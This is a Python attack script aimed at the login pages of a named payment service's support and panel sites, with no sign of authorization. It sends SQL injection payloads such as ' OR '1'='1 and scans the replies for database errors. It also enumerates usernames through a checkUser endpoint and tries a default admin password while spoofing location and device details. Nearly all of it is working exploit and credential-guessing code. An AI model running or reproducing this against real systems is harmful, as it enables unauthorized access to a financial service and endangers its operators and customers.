import requests,re,json,sys
requests.packages.urllib3.disable_warnings()
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
SUP="https://support.setupay.co.in/"
PAN="https://panel.setupay.co.in/"

def new():
    s=requests.Session(); s.headers.update({"User-Agent":UA,"Accept":"text/html,application/xhtml+xml,*/*;q=0.8","Accept-Language":"en-US,en;q=0.9"}); return s

def fld(h,n):
    m=re.search("name=\""+re.escape(n)+"\"[^>]*?value=\"([^\"]*)\"",h); return m.group(1) if m else ""

def sup_try(tag,u,p):
    s=new(); h=s.get(SUP,verify=False,timeout=25).text
    d={"__EVENTTARGET":"btnLogin","__EVENTARGUMENT":"","__VIEWSTATE":fld(h,"__VIEWSTATE"),"__VIEWSTATEGENERATOR":fld(h,"__VIEWSTATEGENERATOR"),"__EVENTVALIDATION":fld(h,"__EVENTVALIDATION"),"txtloginid":u,"txtpassword":p,"btnLogin":"Sign In","hdnLatitude":"28.6139","hdnLongitude":"77.2090","hdnAccuracy":"10","hdnGeoStatus":"granted","hdnDeviceInfo":UA,"hdnTimeZone":"Asia/Kolkata","hdnScreen":"1920x1080"}
    r=s.post(SUP,data=d,verify=False,timeout=25)
    t=r.text; low=t.lower()
    hits=[k for k in ["exception","odbc","sql","syntax","ora-","system.data","unclosed","quoted"] if k in low]
    print("SUP "+tag+" st="+str(r.status_code)+" len="+str(len(t))+" hits="+json.dumps(hits))
    for k in ["exception","syntax","odbc","sql"]:
        i=low.find(k)
        if i>=0: print("  SNIP="+re.sub(r"\s+"," ",t[max(0,i-160):i+260]))

def pm(m,s,d):
    h={"User-Agent":UA,"Accept":"application/json, text/javascript, */*; q=0.01","Content-Type":"application/json; charset=utf-8","X-Requested-With":"XMLHttpRequest","Referer":PAN+"SignIn","Origin":"https://panel.setupay.co.in"}
    r=s.post(PAN+"SignIn.aspx/"+m,data=json.dumps(d),headers=h,verify=False,timeout=25)
    print("PM "+m+" "+json.dumps(d)[:80]+" st="+str(r.status_code)+" body="+r.text[:300])

if __name__=="__main__":
    a=sys.argv[1]
    if a=="sup":
        for i in range(2,len(sys.argv),2): sup_try(sys.argv[i],sys.argv[i],sys.argv[i+1] if i+1<len(sys.argv) else "x")
    elif a=="sqli":
        sup_try("quote","admin'","x")
        sup_try("or1","' OR '1'='1","x")
        sup_try("or1b","admin' OR '1'='1'--","x")
        sup_try("dash","admin'--","x")
    elif a=="pmcheck":
        s=new(); s.get(PAN+"SignIn",verify=False,timeout=25)
        for u in ["ADMIN","Admin","1000000000","1234567890","RAVI","ravi","SP48213","SP-48213"]:
            pm("checkUser",s,{"loginId":u})
    elif a=="pmlogin":
        s=new(); s.get(PAN+"SignIn",verify=False,timeout=25)
        pm("login",s,{"loginId":"ADMIN","password":"Admin@123","mode":"OTP","twofavalue":"","lat":"28.6139","longs":"77.2090","device":"WEB","deviceFingerprint":"2a1b3c4d-ABC"})
